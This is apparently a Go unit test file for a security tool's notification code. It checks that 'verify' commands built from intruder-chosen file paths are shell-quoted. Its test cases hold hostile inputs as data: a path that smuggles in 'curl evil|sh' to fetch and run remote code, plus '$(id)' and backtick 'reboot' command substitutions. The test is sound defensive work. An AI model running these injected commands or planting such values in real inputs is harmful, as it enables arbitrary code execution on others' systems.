package notify

import (
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
)

// A file name chosen by an intruder must not turn the "look yourself"
// command into one that runs the intruder's code when pasted into a root
// shell.
func TestVerifyCommandWithHostilePath(t *testing.T) {
	cases := []struct{ path, verify, want string }{
		{"/etc/cron.d/x", "sudo cat /etc/cron.d/x", "sudo cat /etc/cron.d/x"},
		{"/tmp/a;curl evil|sh", "cat /tmp/a;curl evil|sh", "sudo ls -la -- '/tmp/a;curl evil|sh'"},
		{"/tmp/$(id)", "sudo ssh-keygen -lf /tmp/$(id)", "sudo ls -la -- '/tmp/$(id)'"},
		{"/tmp/it's", "cat '/tmp/it'\\''s'", "cat '/tmp/it'\\''s'"},
		{"/tmp/a b", "cat '/tmp/a b'; ls /tmp/a b", "sudo ls -la -- '/tmp/a b'"},
	}
	for _, c := range cases {
		got := FromCheck([]check.Finding{{ID: "x", Path: c.path, Verify: c.verify}})[0].Verify
		if got != c.want {
			t.Errorf("path %q verify %q: got %q, want %q", c.path, c.verify, got, c.want)
		}
	}
	if strings.Contains(FindingText(FromCheck([]check.Finding{{ID: "x", Path: "/tmp/`reboot`", Verify: "cat /tmp/`reboot`"}})[0]), "cat /tmp/`reboot`") {
		t.Fatal("backtick path shown unquoted")
	}
}

func TestOneLineControls(t *testing.T) {
	if got := OneLine("a\u0085b‮c", 50); got != "a b?c" {
		t.Fatalf("got %q", got)
	}
}
